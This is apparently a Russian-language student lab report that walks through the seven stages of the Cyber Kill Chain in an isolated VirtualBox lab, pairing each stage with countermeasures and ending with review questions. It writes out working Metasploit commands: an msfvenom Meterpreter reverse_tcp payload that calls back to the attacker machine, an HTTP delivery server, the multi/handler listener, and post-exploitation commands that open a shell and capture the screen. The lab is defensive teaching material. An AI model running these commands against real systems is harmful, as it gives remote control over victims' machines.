# Лабораторная работа №6

### Выполнил: Погосян Николай

## Моделирование Kill Chain процедур

**Дисциплина:** Защита программного обеспечения защищённых автоматизированных систем  
**Вариант:** 1  
**Модель:** Cyber Kill Chain (Lockheed Martin)

---

## Цель работы

Изучить модель Cyber Kill Chain, продемонстрировать этапы кибератаки от разведки до достижения цели, а также определить возможные контрмеры на каждом этапе.

---

## Используемая модель Kill Chain

Классическая модель Cyber Kill Chain состоит из 7 этапов:

1. Reconnaissance (Разведка)  
2. Weaponization (Создание оружия)  
3. Delivery (Доставка)  
4. Exploitation (Эксплуатация)  
5. Installation (Установка)  
6. Command & Control (C2)  
7. Actions on Objectives (Действия по достижению цели)

---

## Лабораторная среда

### Атакующая машина
- ОС: Kali Linux
- IP-адрес: `192.168.1.105`
- Инструменты: nmap, msfvenom, Metasploit Framework

### Целевая машина
- ОС: Windows 10 21H2
- IP-адрес: `192.168.1.106`

### Сеть
- Локальная сеть VirtualBox (Host-Only)
- Подсеть: `192.168.1.0/24`

---

## Ход выполнения работы



### Этап 1. Reconnaissance (Разведка)

**Цель:** определить доступные сетевые сервисы целевой системы.

**Действия:**  
На Kali Linux выполнено сканирование портов с помощью nmap:

```bash
nmap -sV 192.168.1.106
```

**Результат:**
Открытые порты не обнаружены. Хост доступен, все порты фильтруются.

Скриншот:

<img width="782" height="263" alt="image" src="https://github.com/user-attachments/assets/0de7cfd4-b81f-4c49-95e4-da9e26d1b0af" />



**Контрмеры:**

* Межсетевые экраны
* Скрытие сервисов
* IDS/IPS

---

### Этап 2. Weaponization (Создание оружия)

**Цель: создать вредоносную нагрузку для удалённого управления системой.**

**Действия:**
Создан payload Meterpreter:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.105 LPORT=4444 -f exe > payload.exe
```

**Результат:**
Сформирован исполняемый файл payload.exe.

Скриншот:

<img width="922" height="254" alt="image" src="https://github.com/user-attachments/assets/b2fc662f-b9ae-4129-9198-45ef074c42d5" />


**Контрмеры:**

* Антивирусы
* EDR-системы
* Анализ файлов в песочнице

---

### Этап 3. Delivery (Доставка)

**Цель: передать payload на целевую машину.**

**Действия:**
На Kali Linux запущен HTTP-сервер:

```bash
python3 -m http.server 80
```
На Windows 10 payload загружен через браузер.

Скриншоты:

<img width="483" height="100" alt="image" src="https://github.com/user-attachments/assets/7a822448-603e-4b6c-aa6b-623bc62954e1" />
<img width="460" height="122" alt="image" src="https://github.com/user-attachments/assets/8db7a669-65d4-4a86-afea-1f102162eb5f" />
<img width="380" height="232" alt="image" src="https://github.com/user-attachments/assets/1d2993bc-bac5-4f9c-9652-d37f89e59c16" />

**Контрмеры:**

* Веб-фильтрация
* Обучение пользователей
* Антифишинговые меры

---

### Этапы 4–5. Exploitation и Installation

**Цель: выполнить payload и закрепиться в системе.**

**Действия:**
На Kali Linux настроен обработчик Metasploit:

```bash
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.105
set LPORT 4444
exploit
```

На Windows 10 выполнен запуск payload.exe.

**Результат:**
Получена Meterpreter-сессия.

Скриншот:

<img width="693" height="591" alt="image" src="https://github.com/user-attachments/assets/06c20974-7b93-44c0-a28a-6e25f003998d" />
<img width="624" height="202" alt="image" src="https://github.com/user-attachments/assets/b21f2b5b-5157-431e-ab9d-01c05dc7fb4b" />
<img width="531" height="499" alt="image" src="https://github.com/user-attachments/assets/af778f0e-ffeb-4f1f-8935-c605f24e51e6" />
<img width="879" height="114" alt="image" src="https://github.com/user-attachments/assets/c4977fdc-7c0c-4490-97d3-70c252ee1f93" />



**Контрмеры:**

* SmartScreen
* Антивирус
* Ограничение прав пользователя

---

### Этап 6. Command & Control (C2)

**Цель: установить управление скомпрометированной системой.**

**Действия:**

```bash
sysinfo
getuid
```

**Результат:**
Подтверждён удалённый доступ и контекст пользователя.

Скриншоты:

<img width="464" height="164" alt="image" src="https://github.com/user-attachments/assets/af1a11ae-6938-4bb9-83f4-77a55c7a76b0" />
<img width="322" height="60" alt="image" src="https://github.com/user-attachments/assets/77ef4b11-f138-4eac-bd9c-82f7231c30ba" />


**Контрмеры:**

* Контроль исходящего трафика
* Анализ DNS
* NDR-системы

---

### Этап 7. Actions on Objectives

**Цель: продемонстрировать возможности злоумышленника.**

**Действия:**

```bash
screenshot
shell
```

**Результат:**
Сделан скриншот экрана жертвы и получена командная строка Windows.

Скриншоты:

<img width="373" height="34" alt="image" src="https://github.com/user-attachments/assets/887f85d7-8ebe-400c-87a3-75fda2d6de38" />
<img width="545" height="148" alt="image" src="https://github.com/user-attachments/assets/ce8ff7d0-0e9a-456d-95d3-f6b68540c03b" />
<img width="948" height="920" alt="image" src="https://github.com/user-attachments/assets/b878f4ca-7fd8-4741-83e6-2336e9863130" />


**Контрмеры:**

* DLP-системы
* Контроль доступа
* Резервное копирование

--- 

### Ответы на контрольные вопросы

1. Что такое Kill Chain?

Kill Chain — это модель, описывающая этапы кибератаки от начальной разведки до достижения цели.

2. Кто разработал модель Cyber Kill Chain?

Компания Lockheed Martin.

3. Основная идея модели?

Разорвать цепочку атаки на любом этапе и предотвратить её развитие.

4. Почему этап C2 критически важен?

Без канала управления злоумышленник не может контролировать скомпрометированную систему.

5. Почему автоматический сканер не заменяет аналитика?

Сканеры не учитывают контекст, бизнес-ценность активов и часто дают ложные срабатывания.


---

### Вывод

В ходе лабораторной работы была успешно смоделирована атака по модели Cyber Kill Chain. Каждый этап атаки был реализован и проанализирован, а также рассмотрены возможные защитные меры.
